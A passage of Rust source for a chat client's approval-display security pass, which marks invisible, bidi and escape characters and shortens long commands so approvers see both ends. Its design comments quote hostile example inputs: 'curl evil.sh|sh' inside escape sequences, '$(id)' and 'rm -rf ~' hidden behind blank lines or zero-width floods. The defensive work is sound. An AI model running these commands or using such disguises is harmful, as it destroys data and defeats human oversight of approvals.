//! Security pass for text shown on approval surfaces (commands, file paths, tool arguments,
//! titles, reasons and button labels).
//!
//! Replaces every invisible, direction-changing, control, unusual-space and terminal escape
//! character with a visible labelled marker (such as `⟨U+202E RLO⟩` or `⟨U+001B ESC⟩`), and
//! shortens very long text to its start plus end with an explicit `⟨… N characters hidden …⟩` gap
//! so the user sees both ends of what they approve and can open the whole text in place.
//!
//! Approve/deny RPC payloads and clipboard copy always use the untouched original text from
//! `ChatState`; this module produces display projections only.
//!
//! CDXC:SessionChat 2026-11-29 WHY: Three rules a security review of the first version asked for, which the code below must keep. (1) A marker stands for characters that draw nothing or move the cursor, and for nothing else: every printable character of the original stays ordinary text, so an escape sequence is marked at its ESC only (`ESC ] ;curl evil.sh|sh; BEL` used to draw the command inside the marker's chip, and `ESC [ ; $(id)` split `$(id)` across chip and text). (2) Nothing a command can type looks like a marker or a gap: the two brackets every marker and gap is written in (U+27E8, U+27E9) are themselves marked when they come from the text. (3) Shortening never lets blank space or invisible characters stand in for an end: blank characters and markers at the very end are counted in a gap of their own and the end shown is the last drawn text that is there (`echo ok`, `rm -rf ~`, then seven blank lines used to show an empty end, and about 46 alternating zero-width characters, which a run's count does not collapse, filled the end and pushed the real end into the gap). (4) Where gxserver cut the text before it reached the chat, or wrote a note into it, its line is a gap of its own in gxserver's words that no command can type, and the gap around it counts what gxserver left out too (a 100,047 character command showed "2832 characters hidden" while 98,847 were hidden; a panel's count line read as a typed command line). (5) The phone's quick approval card keeps Allow one tap away (Q183), so it draws a compact view that fits without scrolling: start, counted gap and real end (`compact`). (6) The full view draws at most `FULL_MAX_MARKERS` full markers and `FULL_MAX_SHORT_MARKERS` short ones, so a megabyte of invisible characters, alone or between visible ones, cannot make a document twenty times its size; past the full markers only the markers fold, each later run into one short marker span named by the kinds it holds (`⟨CR⟩`, `⟨NBSP ×3⟩`, `⟨CR ZWSP⟩`), and past the short ones into a count written into the text, each stage after one gap that counts them all, never text (the fourth review: folding the middle into one gap hid `curl evil.sh|sh;` between two floods of 1,001 zero-width characters; the reviews of #862 and #866: plain-text counts lost the marker's tint and its name, and short spans without a limit made a document 19 to 23 times its text). (7) gxserver's own short lines at the start do not count against a view's start, so a note never pushes the command out of the phone's compact view. (8) At most `MAX_SERVER_CUTS` cut positions are read, each only for a line as short as gxserver writes, so forged positions from a paired computer cannot make the pass slow.

use serde::{Deserialize, Serialize};
use serde_json::{json, Value};

/// Ordinary visible text inside an approval display.
pub const SPAN_TEXT: &str = "text";
/// A labelled marker replacing an invisible, bidi, control, or escape character.
pub const SPAN_MARKER: &str = "marker";
/// The `⟨… N characters hidden …⟩` gap between the start and end of shortened text, and the
/// `⟨… N blank lines at the end …⟩` gap after it.
pub const SPAN_GAP: &str = "gap";

/// Text longer than this many characters, or with more than [`SHORTEN_MAX_LINES`] lines, is
/// shortened to start + gap + end in its default preview.
///
/// CDXC:SessionChat 2026-11-29 WHY: The first version shortened above 280 characters or 6 lines to 3 + 2 lines, which hid the middle of ordinary multi-line commands that the cards used to show whole in a scroll box. The review's numbers: only above about 20 lines or 1,500 characters.
const SHORTEN_MAX_CHARS: usize = 1_500;
const SHORTEN_MAX_LINES: usize = 20;
/// Most drawn characters kept at the start and at the end of shortened text.
const HEAD_CHARS: usize = 600;
const TAIL_CHARS: usize = 600;
/// Most lines kept at the start and at the end when shortening by lines.
const HEAD_LINES: usize = 8;
const TAIL_LINES: usize = 6;
/// A single-line middle shorter than this is not worth a gap.
const MIN_OMITTED_CHARS: usize = 24;

/// When and how text is shortened: above `max_chars` characters or `max_lines` lines, to its start
/// and end.
struct Budget {
    max_chars: usize,
    max_lines: usize,
    head_chars: usize,
    tail_chars: usize,
    head_lines: usize,
    tail_lines: usize,
}

/// The cards' shortened view.
const SHORT: Budget = Budget {
    max_chars: SHORTEN_MAX_CHARS,
    max_lines: SHORTEN_MAX_LINES,
    head_chars: HEAD_CHARS,
    tail_chars: TAIL_CHARS,
    head_lines: HEAD_LINES,
    tail_lines: TAIL_LINES,
};

/// The phone's quick approval card (`compact`): about eight lines of a phone's width, so its
/// start, gap and real end show above Allow without scrolling.
const COMPACT: Budget = Budget {
    max_chars: 240,
    max_lines: 6,
    head_chars: 90,
    tail_chars: 110,
    head_lines: 2,
    tail_lines: 3,
};

/// The most full markers the full view draws; past them each run of markers is one short marker
/// ([`full_spans`]).
const FULL_MAX_MARKERS: usize = 2_000;

/// The most short markers the full view draws after [`FULL_MAX_MARKERS`]; past them each run is a
/// count written into the text.
const FULL_MAX_SHORT_MARKERS: usize = 2_000;

/// The most kinds a short marker names; the rest it counts (`+2`).
const FOLDED_RUN_NAMES: usize = 3;

/// The kinds a short marker names first, wherever they sit in its run: the ones that move the
/// cursor or change the order a line is read in, so what follows them does not draw where it is
/// written.
///
/// CDXC:SessionChat 2026-11-29 WHY: A short marker named the first three kinds of its run and counted the rest, so three zero-width kinds in front of a carriage return drew `ZWSP ZWNJ ZWJ +1` and hid the one character that moves the cursor; `+N` counted the characters of the unnamed kinds instead of the kinds, and the count of the whole run was left off when it mattered (the security review of #869, finding C).
const FOLDED_RUN_FIRST: &[&str] = &[
    "CR", "BS", "ESC", "NEL", "LS", "PS", "LRE", "RLE", "PDF", "LRO", "RLO", "LRI", "RLI", "FSI",
    "PDI", "LRM", "RLM", "ALM",
];

/// The most gxserver cut positions read for one text: gxserver writes at most a few (two notes
/// and one count line).
const MAX_SERVER_CUTS: usize = 8;

/// The longest line gxserver writes into a text, in characters (its count line and notes are
/// under 120); a longer line at a cut position is not one of its own.
const SERVER_LINE_MAX_CHARS: usize = 240;

/// A count of characters that cannot overflow, whatever a client was sent.
fn total(counts: impl Iterator<Item = usize>) -> usize {
    counts.fold(0, usize::saturating_add)
}

fn is_zero(value: &usize) -> bool {
    *value == 0
}

/// One styled run of approval display text.
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct ApprovalTextSpan {
    /// `"text"`, `"marker"`, or `"gap"`.
    pub kind: String,
    pub text: String,
}

/// Processed display representation of one approval field (command, path, arguments, reason, etc.).
#[derive(Clone, Debug, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct ApprovalDisplay {
    /// Start + gap + end spans when shortened; absent when the full text is shown directly.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub short: Option<Vec<ApprovalTextSpan>>,
    /// A smaller start + gap + end, for the phone's quick approval card; absent when the full text
    /// already fits it (or the text is never shortened).
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub compact: Option<Vec<ApprovalTextSpan>>,
    /// Full text with every hidden/bidi/control/escape character replaced by a `"marker"` span.
    pub full: Vec<ApprovalTextSpan>,
    /// True when at least one hidden/bidi/control/escape character was replaced.
    #[serde(default, skip_serializing_if = "std::ops::Not::not")]
    pub has_hidden: bool,
    /// Number of original characters `full` shows as markers.
    #[serde(default, skip_serializing_if = "is_zero")]
    pub hidden_count: usize,
    /// Number of original characters omitted in `short` (`0` when not shortened).
    #[serde(default, skip_serializing_if = "is_zero")]
    pub omitted_chars: usize,
    /// Plain-text flattening of `short` (or `full` when not shortened), for tooltips/a11y/fallback.
    pub preview_text: String,
    /// Plain-text flattening of `full`, for expanded fallbacks.
    pub full_text: String,
}

/// Display projections for a hook approval card (`prompt.kind == "approval"`), carried on
/// `questionCard.approvalDisplay` while `prompt.summary` keeps the exact original text.
#[derive(Clone, Debug, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct ApprovalCardDisplay {
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub command: Option<ApprovalDisplay>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub detail: Option<ApprovalDisplay>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub reason: Option<ApprovalDisplay>,
    /// What gxserver left out of the command before it reached the card, said under it
    /// ([`server_cut_note`]).
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub command_cut: Option<String>,
}

/// Which characters a field marks.
///
/// CDXC:SessionChat 2026-11-29 WHY: Marking everything everywhere put markers on the no-break spaces of French, the full-width space of Japanese, the joiners of Persian and Indic words and every emoji's selector in titles and reasons, which teaches people to ignore markers. What will run (a command, a path, a tool's arguments, an answer's label) keeps every marker; what an agent says about it (a title, a reason, where it comes from) keeps the ones that can hide or reorder text: controls, direction changes, zero-width, tag and filler characters.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
enum Tier {
    /// Commands, paths, arguments and answer labels: every marker.
    Code,
    /// Titles, reasons and sources: unusual spaces stay spaces, and a joiner or selector that
    /// sits inside a word or an emoji stays part of it.
    Prose,
}

/// One drawn piece of the text: a character, or a marker standing for one or more of the same.
struct Token {
    /// The character itself, for ordinary text.
    ch: char,
    /// The marker's name (`U+200B ZWSP`), for a marker.
    marker: Option<String>,
    /// How many original characters this piece stands for (a run of one marker counts them all;
    /// for gxserver's cut, the characters it left out).
    orig_chars: usize,
    /// gxserver's own line in the text ([`ServerCut`]), in its words: drawn as a gap, never as
    /// text.
    cut: Option<String>,
}

impl Token {
    fn is_marker(&self) -> bool {
        self.marker.is_some()
    }

    fn is_newline(&self) -> bool {
        self.marker.is_none() && self.cut.is_none() && self.ch == '\n'
    }

    /// A space, tab or line break: text that draws nothing.
    fn is_blank(&self) -> bool {
        self.marker.is_none() && self.cut.is_none() && matches!(self.ch, ' ' | '\t' | '\n')
    }

    fn text(ch: char) -> Self {
        Token {
            ch,
            marker: None,
            orig_chars: 1,
            cut: None,
        }
    }

    /// How many characters it takes on screen.
    fn drawn_chars(&self) -> usize {
        if self.cut.is_some() || self.marker.is_some() {
            self.display().chars().count()
        } else {
            1
        }
    }

    fn display(&self) -> String {
        if let Some(words) = &self.cut {
            return marker(words);
        }
        match &self.marker {
            // A run of the same marker is one marker with its count, so a flood of one invisible
            // character costs one marker to draw and to send.
            Some(name) if self.orig_chars > 1 => {
                marker(&format!("{name} \u{d7}{}", self.orig_chars))
            }
            Some(name) => marker(name),
            None => self.ch.to_string(),
        }
    }
}

/// Inspects `raw` text that will run or be acted on (a command, a path, a tool's arguments),
/// replacing every hidden, bidi, control, unusual-space and escape character with a labelled
/// marker, and optionally shortening very long text to start + `⟨… N characters hidden …⟩` + end.
pub fn inspect(raw: &str, shorten: bool) -> ApprovalDisplay {
    inspect_tier(raw, shorten, Tier::Code, &[])
}

/// Where gxserver cut a text before it reached the chat: the line it put in place of what it left
/// out (`… 96047 characters not shown …`, server/src/session_chat_approval_cut.rs) starts at
/// character `at`, and stands for `omitted_chars` characters (0 when gxserver counted lines).
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub struct ServerCut {
    pub at: usize,
    pub omitted_chars: usize,
}

impl ServerCut {
    /// The cut of a hook approval's summary (`summaryCutAt`, `summaryOmittedChars` on the prompt).
    pub fn of_summary(prompt: &Value) -> Option<Self> {
        Self::read(prompt, "summaryCutAt", "summaryOmittedChars")
    }

    /// The cut of a Claude permission panel's command (`contentCutAt` on its `permissionRequest`),
    /// in the content as the card draws it: with its leading blanks trimmed.
    pub fn of_permission_content(request: &Value) -> Option<Self> {
        let leading = request
            .get("content")
            .and_then(Value::as_str)
            .map_or(0, |raw| {
                raw.chars().count() - raw.trim_start().chars().count()
            });
        let cut = Self::read(request, "contentCutAt", "")?;
        Some(ServerCut {
            at: cut.at.checked_sub(leading)?,
            ..cut
        })
    }

    /// The lines gxserver wrote into a panel's command (`approvalCommandCuts` on a terminal
    /// notice: a count of what it left out, a note that the start is not on the screen), at their
    /// places in `approvalCommand` as sent.
    pub fn of_approval_command(notice: &Value) -> Vec<Self> {
        notice
            .get("approvalCommandCuts")
            .and_then(Value::as_array)
            .map(|cuts| {
                let mut read: Vec<Self> = cuts
                    .iter()
                    .filter_map(|cut| Self::read(cut, "at", "omittedChars"))
                    .collect();
                // Each position once and no more than gxserver writes, so every reader of the
                // list (the notice card's line search too) is bounded.
                read.sort_unstable_by_key(|cut| cut.at);
                read.dedup_by_key(|cut| cut.at);
                read.truncate(MAX_SERVER_CUTS);
                read
            })
            .unwrap_or_default()
    }

    /// `cuts` in the text once its first `by` characters are dropped.
    pub fn shifted(cuts: &[Self], by: usize) -> Vec<Self> {
        cuts.iter()
            .filter_map(|cut| {
                Some(ServerCut {
                    at: cut.at.checked_sub(by)?,
                    ..*cut
                })
            })
            .collect()
    }

    fn read(value: &Value, at: &str, omitted: &str) -> Option<Self> {
        let at = usize::try_from(value.get(at)?.as_u64()?).ok()?;
        let omitted_chars = value
            .get(omitted)
            .and_then(Value::as_u64)
            .map_or(0, |count| usize::try_from(count).unwrap_or(usize::MAX));
        Some(ServerCut { at, omitted_chars })
    }
}

/// [`inspect`] for text gxserver may have cut or written into ([`ServerCut`]): each of its lines
/// becomes a gap in its own words that no command can type, and a shortened view's gap counts what
/// gxserver left out as well.
pub fn inspect_cut(raw: &str, shorten: bool, cuts: &[ServerCut]) -> ApprovalDisplay {
    inspect_tier(raw, shorten, Tier::Code, cuts)
}

/// The line under a command that says gxserver left part of it out, or `None` when it did not or
/// counted lines (the permission card says those itself).
pub fn server_cut_note(cuts: &[ServerCut]) -> Option<String> {
    let omitted = total(cuts.iter().map(|cut| cut.omitted_chars));
    (omitted > 0).then(|| {
        format!(
            "The computer left out {}. Copy gives the shortened text.",
            count_words(omitted, "character", "characters")
        )
    })
}

/// Inspects `raw` text an agent wrote about what it asks (a title, a reason, where it comes
/// from): the markers that can hide or reorder text, never shortened.
pub fn inspect_prose(raw: &str) -> ApprovalDisplay {
    inspect_tier(raw, false, Tier::Prose, &[])
}

fn inspect_tier(raw: &str, shorten: bool, tier: Tier, cuts: &[ServerCut]) -> ApprovalDisplay {
    let tokens = tokenize(raw, tier, cuts);
    let hidden_count = total(
        tokens
            .iter()
            .filter(|t| t.is_marker())
            .map(|t| t.orig_chars),
    );
    let full = full_spans(&tokens);
    let full_text = flatten_spans(&full);

    let (short, omitted_chars) = if shorten {
        shorten_tokens(&tokens, &SHORT)
    } else {
        (None, 0)
    };
    let compact = if shorten {
        shorten_tokens(&tokens, &COMPACT).0
    } else {
        None
    };
    let preview_text = short
        .as_deref()
        .map(flatten_spans)
        .unwrap_or_else(|| full_text.clone());

    ApprovalDisplay {
        short,
        compact,
        full,
        has_hidden: hidden_count > 0,
        hidden_count,
        omitted_chars,
        preview_text,
        full_text,
    }
}

/// `raw` as one string with every marker written out (no shortening), for the places that draw a
/// plain string: an answer's label, a tooltip, a settled row.
pub fn plain_visible(raw: &str) -> String {
    if !raw.chars().any(needs_a_look) {
        return raw.to_string();
    }
    inspect_tier(raw, false, Tier::Code, &[]).full_text
}

/// [`plain_visible`] for text an agent wrote about what it asks ([`inspect_prose`]).
pub fn plain_visible_prose(raw: &str) -> String {
    if !raw.chars().any(needs_a_look) {
        return raw.to_string();
    }
    inspect_tier(raw, false, Tier::Prose, &[]).full_text
}

/// Whether a character draws nothing a person can read in a command: a space, tab or line break,
/// or one the pass marks. gxserver chooses the end it keeps of a long command from the text before
/// such characters (server/src/session_chat_approval_cut.rs), as the shortened view does here.
pub fn draws_nothing(ch: char) -> bool {
    matches!(ch, ' ' | '\t' | '\n') || (needs_a_look(ch) && marker_name(ch).is_some())
}

/// Whether a character could be marked at all: anything outside printable ASCII, tab and newline.
fn needs_a_look(ch: char) -> bool {
    !(matches!(ch, '\t' | '\n') || (' '..='~').contains(&ch))
}

/// `text` as Markdown that draws as exactly those characters: every ASCII punctuation mark
/// escaped, and each line's leading blanks dropped (four of them would start a code block). For
/// an agent's words placed in text a Markdown view draws, after [`plain_visible`] made their
/// hidden characters visible.
pub fn markdown_plain(text: &str) -> String {
    let mut out = String::with_capacity(text.len() + text.len() / 8);
    for (index, line) in text.lines().enumerate() {
        if index > 0 {
            out.push('\n');
        }
        for ch in line.trim_start_matches([' ', '\t']).chars() {
            if ch.is_ascii_punctuation() {
                out.push('\\');
            }
            out.push(ch);
        }
    }
    out
}

/// `text` as a Markdown code block that no line of it can close: its fence is one backtick
/// longer than the longest run of backticks in the text (three at least). For a command placed in
/// text a Markdown view draws, after [`plain_visible`] made its hidden characters visible.
pub fn markdown_fenced(text: &str) -> String {
    let mut longest = 0usize;
    let mut run = 0usize;
    for ch in text.chars() {
        run = if ch == '`' { run + 1 } else { 0 };
        longest = longest.max(run);
    }
    let fence = "`".repeat((longest + 1).max(3));
    format!("{fence}\n{text}\n{fence}")
}

/// Convenience wrapper returning [`inspect`] serialized as JSON.
pub fn inspect_value(raw: &str, shorten: bool) -> Value {
    json!(inspect(raw, shorten))
}

fn flatten_spans(spans: &[ApprovalTextSpan]) -> String {
    let mut out = String::new();
    for span in spans {
        out.push_str(&span.text);
    }
    out
}

fn merge_tokens(tokens: &[Token]) -> Vec<ApprovalTextSpan> {
    let mut spans: Vec<ApprovalTextSpan> = Vec::new();
    for token in tokens {
        if token.cut.is_some() {
            push_gap_span(&mut spans, token.display());
        } else if token.is_marker() {
            spans.push(ApprovalTextSpan {
                kind: SPAN_MARKER.to_string(),
                text: token.display(),
            });
        } else if let Some(last) = spans.last_mut().filter(|s| s.kind == SPAN_TEXT) {
            last.text.push(token.ch);
        } else {
            spans.push(ApprovalTextSpan {
                kind: SPAN_TEXT.to_string(),
                text: token.ch.to_string(),
            });
        }
    }
    spans
}

/// `tokens` as spans, with at most [`FULL_MAX_MARKERS`] full markers. Past them every printable
/// character still draws as text: only the markers fold, each later run of them (markers with no
/// text between) into one short marker (`⟨CR⟩`, `⟨NBSP ×3⟩`, `⟨3⟩` for mixed kinds), after one gap
/// that says so and how many characters they hold in all.
fn full_spans(tokens: &[Token]) -> Vec<ApprovalTextSpan> {
    let markers = tokens.iter().filter(|t| t.is_marker()).count();
    if markers <= FULL_MAX_MARKERS {
        return merge_tokens(tokens);
    }
    let Some(fold_from) = tokens
        .iter()
        .enumerate()
        .filter(|(_, t)| t.is_marker())
        .nth(FULL_MAX_MARKERS)
        .map(|(index, _)| index)
    else {
        return merge_tokens(tokens);
    };
    let folded = total(
        tokens[fold_from..]
            .iter()
            .filter(|t| t.is_marker())
            .map(|t| t.orig_chars),
    );
    let mut spans = merge_tokens(&tokens[..fold_from]);
    push_gap_span(
        &mut spans,
        marker(&format!(
            "\u{2026} from here markers are short, named by the kinds they hold (\u{d7}N is N characters in a row), {} in all \u{2026}",
            folded
        )),
    );
    let mut index = fold_from;
    let mut short_spans = 0usize;
    let mut counted_in_text = false;
    while index < tokens.len() {
        let token = &tokens[index];
        if token.is_marker() {
            if short_spans == FULL_MAX_SHORT_MARKERS && !counted_in_text {
                counted_in_text = true;
                // Past the short markers too, each run is a count written into the text, so the
                // document stays a few times the size of the text whatever it holds.
                let rest = total(
                    tokens[index..]
                        .iter()
                        .filter(|t| t.is_marker())
                        .map(|t| t.orig_chars),
                );
                push_gap_span(
                    &mut spans,
                    marker(&format!(
                        "\u{2026} from here each \u{27E8}N\u{27E9} in the text is N invisible/control characters in a row, {rest} in all \u{2026}"
                    )),
                );
            }
            let mut run = 0usize;
            // Every kind the run holds, counted once; the kinds named first, then the first few
            // others, each in the order it comes.
            let mut seen: std::collections::BTreeSet<&str> = std::collections::BTreeSet::new();
            let mut first: Vec<&str> = Vec::new();
            let mut others: Vec<&str> = Vec::new();
            while index < tokens.len() && tokens[index].is_marker() {
                run = run.saturating_add(tokens[index].orig_chars);
                let name = short_marker_name(tokens[index].marker.as_deref().unwrap_or_default());
                if seen.insert(name) {
                    if FOLDED_RUN_FIRST.contains(&name) {
                        first.push(name);
                    } else if others.len() < FOLDED_RUN_NAMES {
                        others.push(name);
                    }
                }
                index += 1;
            }
            let kinds: Vec<&str> = first
                .into_iter()
                .chain(others)
                .take(FOLDED_RUN_NAMES)
                .collect();
            let more_kinds = seen.len() - kinds.len();
            if short_spans >= FULL_MAX_SHORT_MARKERS {
                // Written in the marker brackets, which text cannot hold unmarked, so no command
                // can type a count of its own.
                push_text_span(&mut spans, &marker(&run.to_string()));
                continue;
            }
            short_spans += 1;
            // A marker span like every other, so it keeps the marker's tint, named by the kinds
            // it holds (`⟨CR⟩`, `⟨NBSP ×3⟩`, `⟨CR ZWSP⟩`, `⟨CR RLO ZWSP +2 ×9⟩`): up to three
            // names, how many more kinds, and how many characters whenever the run holds more
            // than the names written.
            let mut label = kinds.join(" ");
            if more_kinds > 0 {
                label.push_str(&format!(" +{more_kinds}"));
            }
            if run > kinds.len() {
                label.push_str(&format!(" \u{d7}{run}"));
            }
            spans.push(ApprovalTextSpan {
                kind: SPAN_MARKER.to_string(),
                text: marker(&label),
            });
            continue;
        }
        if token.cut.is_some() {
            push_gap_span(&mut spans, token.display());
        } else {
            let mut buffer = [0u8; 4];
            push_text_span(&mut spans, token.ch.encode_utf8(&mut buffer));
        }
        index += 1;
    }
    spans
}

/// A marker's name without its code point (`U+000D CR` is `CR`), for a folded run.
fn short_marker_name(name: &str) -> &str {
    name.strip_prefix("U+")
        .and_then(|rest| rest.split_once(' '))
        .map_or(name, |(_, short)| short)
}

fn push_text_span(spans: &mut Vec<ApprovalTextSpan>, text: &str) {
    if text.is_empty() {
        return;
    }
    if let Some(last) = spans.last_mut().filter(|s| s.kind == SPAN_TEXT) {
        last.text.push_str(text);
    } else {
        spans.push(ApprovalTextSpan {
            kind: SPAN_TEXT.to_string(),
            text: text.to_string(),
        });
    }
}

fn push_gap_span(spans: &mut Vec<ApprovalTextSpan>, label: String) {
    spans.push(ApprovalTextSpan {
        kind: SPAN_GAP.to_string(),
        text: label,
    });
}

fn count_words(count: usize, one: &str, many: &str) -> String {
    format!("{count} {}", if count == 1 { one } else { many })
}

/// The gap that stands for the hidden middle. Written in the marker brackets, which text cannot
/// contain unmarked, so a command cannot spell a gap of its own.
fn middle_gap_label(omitted: &[Token]) -> String {
    let chars = total(omitted.iter().map(|t| t.orig_chars));
    let hidden = total(
        omitted
            .iter()
            .filter(|t| t.is_marker())
            .map(|t| t.orig_chars),
    );
    let chars = count_words(chars, "character", "characters");
    if hidden > 0 {
        marker(&format!(
            "\u{2026} {chars} hidden ({hidden} invisible/control) \u{2026}"
        ))
    } else {
        marker(&format!("\u{2026} {chars} hidden \u{2026}"))
    }
}

/// The gap that stands for blank characters cut from the very end.
fn trailing_gap_label(trailing: &[Token]) -> String {
    let lines = trailing.iter().filter(|t| t.is_newline()).count();
    let blanks = trailing.iter().filter(|t| t.is_blank()).count();
    let hidden = total(
        trailing
            .iter()
            .filter(|t| t.is_marker())
            .map(|t| t.orig_chars),
    );
    let mut words = Vec::new();
    if lines > 0 {
        words.push(count_words(lines, "blank line", "blank lines"));
    } else if blanks > 0 {
        words.push(count_words(blanks, "blank character", "blank characters"));
    }
    if hidden > 0 {
        words.push(count_words(
            hidden,
            "invisible/control character",
            "invisible/control characters",
        ));
    }
    marker(&format!(
        "\u{2026} {} at the end \u{2026}",
        words.join(" and ")
    ))
}

fn line_count(tokens: &[Token]) -> usize {
    tokens.iter().filter(|t| t.is_newline()).count() + 1
}

fn shorten_tokens(tokens: &[Token], budget: &Budget) -> (Option<Vec<ApprovalTextSpan>>, usize) {
    let total_chars = total(tokens.iter().map(|t| t.orig_chars));
    if total_chars <= budget.max_chars && line_count(tokens) <= budget.max_lines {
        return (None, 0);
    }

    // Blank characters and markers at the very end are not an end worth showing: they are counted
    // in a gap of their own, and the end is chosen from the drawn text before them.
    let mut content_end = tokens.len();
    while content_end > 0
        && (tokens[content_end - 1].is_blank() || tokens[content_end - 1].is_marker())
    {
        content_end -= 1;
    }
    if tokens.len() - content_end < 2 {
        content_end = tokens.len();
    }
    let (body, trailing) = tokens.split_at(content_end);
    let trailing_chars = total(trailing.iter().map(|t| t.orig_chars));
    let finish = |mut spans: Vec<ApprovalTextSpan>, omitted: usize| {
        if !trailing.is_empty() {
            push_text_span(&mut spans, "\n");
            push_gap_span(&mut spans, trailing_gap_label(trailing));
        }
        (Some(spans), omitted.saturating_add(trailing_chars))
    };

    let body_chars = total(body.iter().map(|t| t.orig_chars));
    let body_lines = line_count(body);
    if body_chars <= budget.max_chars && body_lines <= budget.max_lines {
        return if trailing.is_empty() {
            (None, 0)
        } else {
            finish(merge_tokens(body), 0)
        };
    }

    let multiline_cut = body_lines > budget.max_lines;

    // The start: up to HEAD_CHARS drawn characters (and HEAD_LINES lines when cutting by lines).
    let mut head_end;
    let mut head_chars = 0usize;
    let mut head_lines = 1usize;
    let mut head_cut_at_line = false;
    // gxserver's own lines at the very start (a note that the start is above the screen) and
    // their line breaks are kept and do not count against the start, so a note never pushes the
    // command out of the start shown.
    let mut free_until = 0usize;
    while free_until < body.len() && body[free_until].cut.is_some() {
        free_until += 1;
        if body.get(free_until).is_some_and(Token::is_newline) {
            free_until += 1;
        }
    }
    head_end = free_until;
    while head_end < body.len() {
        let token = &body[head_end];
        if multiline_cut && token.is_newline() && head_lines >= budget.head_lines {
            head_cut_at_line = true;
            break;
        }
        if head_end > free_until && head_chars + token.drawn_chars() > budget.head_chars {
            break;
        }
        head_chars += token.drawn_chars();
        if token.is_newline() {
            head_lines += 1;
        }
        head_end += 1;
    }

    // The end: up to TAIL_CHARS drawn characters (and TAIL_LINES lines when cutting by lines).
    let mut tail_start = body.len();
    let mut tail_chars = 0usize;
    let mut tail_lines = 1usize;
    let mut tail_cut_at_line = false;
    while tail_start > head_end {
        let token = &body[tail_start - 1];
        if multiline_cut && token.is_newline() && tail_lines >= budget.tail_lines {
            tail_cut_at_line = true;
            break;
        }
        if tail_start < body.len() && tail_chars + token.drawn_chars() > budget.tail_chars {
            break;
        }
        tail_chars += token.drawn_chars();
        if token.is_newline() {
            tail_lines += 1;
        }
        tail_start -= 1;
    }

    let omitted = &body[head_end..tail_start];
    let omitted_chars = total(omitted.iter().map(|t| t.orig_chars));
    // What opening the whole text shows: gxserver's cut stays a gap there too.
    let revealed_chars = total(
        omitted
            .iter()
            .filter(|t| t.cut.is_none())
            .map(|t| t.orig_chars),
    );
    if omitted_chars == 0 || (!multiline_cut && omitted_chars < MIN_OMITTED_CHARS) {
        return if trailing.is_empty() {
            (None, 0)
        } else {
            finish(merge_tokens(body), 0)
        };
    }

    // The gap takes the place of the line breaks it is cut at, so they are not drawn twice.
    let own_line_gap = head_cut_at_line || tail_cut_at_line;
    let mut spans = merge_tokens(&body[..head_end]);
    if own_line_gap {
        if let Some(last) = spans.last_mut().filter(|s| s.kind == SPAN_TEXT) {
            while last.text.ends_with('\n') {
                last.text.pop();
            }
        }
        push_text_span(&mut spans, "\n");
        push_gap_span(&mut spans, middle_gap_label(omitted));
        push_text_span(&mut spans, "\n");
    } else {
        push_text_span(&mut spans, " ");
        push_gap_span(&mut spans, middle_gap_label(omitted));
        push_text_span(&mut spans, " ");
    }

    let mut tail_spans = merge_tokens(&body[tail_start..]);
    if own_line_gap {
        if let Some(first) = tail_spans.first_mut().filter(|s| s.kind == SPAN_TEXT) {
            let trimmed = first.text.trim_start_matches('\n');
            if trimmed.len() != first.text.len() {
                first.text = trimmed.to_string();
            }
        }
    }
    for span in tail_spans {
        if span.kind == SPAN_TEXT {
            push_text_span(&mut spans, &span.text);
        } else {
            spans.push(span);
        }
    }

    finish(spans, revealed_chars)
}

/// The character range of gxserver's line in `chars`, when `cut` points at one: it starts with
/// `…`, ends with `…` before the next line break, and sits on a line of its own.
fn cut_range(chars: &[char], cut: ServerCut) -> Option<(usize, usize)> {
    let at = cut.at;
    if chars.get(at) != Some(&'\u{2026}') || (at > 0 && chars[at - 1] != '\n') {
        return None;
    }
    let scan_end = chars
        .len()
        .min(at.saturating_add(SERVER_LINE_MAX_CHARS + 1));
    let end = match chars[at..scan_end].iter().position(|&ch| ch == '\n') {
        Some(offset) => at + offset,
        None if scan_end == chars.len() => chars.len(),
        None => return None,
    };
    (end > at + 1 && chars[end - 1] == '\u{2026}').then_some((at, end))
}

fn tokenize(raw: &str, tier: Tier, cuts: &[ServerCut]) -> Vec<Token> {
    let chars: Vec<char> = raw.chars().collect();
    let mut tokens: Vec<Token> = Vec::with_capacity(chars.len());
    // Each position once, and no more than gxserver ever writes, before any is read.
    let mut cuts = cuts.to_vec();
    cuts.sort_unstable_by_key(|cut| cut.at);
    cuts.dedup_by_key(|cut| cut.at);
    cuts.truncate(MAX_SERVER_CUTS);
    let mut cut_ranges: Vec<(usize, usize, usize)> = cuts
        .iter()
        .filter_map(|&cut| {
            cut_range(&chars, cut).map(|(start, end)| (start, end, cut.omitted_chars))
        })
        .collect();
    cut_ranges.sort_unstable();
    cut_ranges.dedup_by_key(|(start, _, _)| *start);
    let mut next_cut = cut_ranges.iter().peekable();
    let mut skip_until = 0usize;
    for (index, &ch) in chars.iter().enumerate() {
        if index < skip_until {
            continue;
        }
        // A line that starts inside one already drawn as a gap is not one of its own.
        while next_cut.peek().is_some_and(|(start, _, _)| *start < index) {
            next_cut.next();
        }
        if let Some(&&(start, end, omitted_chars)) = next_cut.peek() {
            if index == start {
                next_cut.next();
                // gxserver's own words, with anything a font draws as nothing written out.
                let words: String = chars[start..end].iter().collect();
                tokens.push(Token {
                    ch,
                    marker: None,
                    orig_chars: omitted_chars,
                    cut: Some(plain_visible(&words)),
                });
                skip_until = end;
                continue;
            }
        }
        let name = marker_name(ch).filter(|_| {
            tier == Tier::Code
                || !prose_keeps(
                    ch,
                    index.checked_sub(1).map(|before| chars[before]),
                    chars.get(index + 1).copied(),
                )
        });
        match name {
            Some(name) => match tokens.last_mut() {
                Some(last) if last.marker.as_deref() == Some(name.as_str()) => {
                    last.orig_chars += 1;
                }
                _ => tokens.push(Token {
                    ch,
                    marker: Some(name),
                    orig_chars: 1,
                    cut: None,
                }),
            },
            None => tokens.push(Token::text(ch)),
        }
    }
    tokens
}

fn marker(inner: &str) -> String {
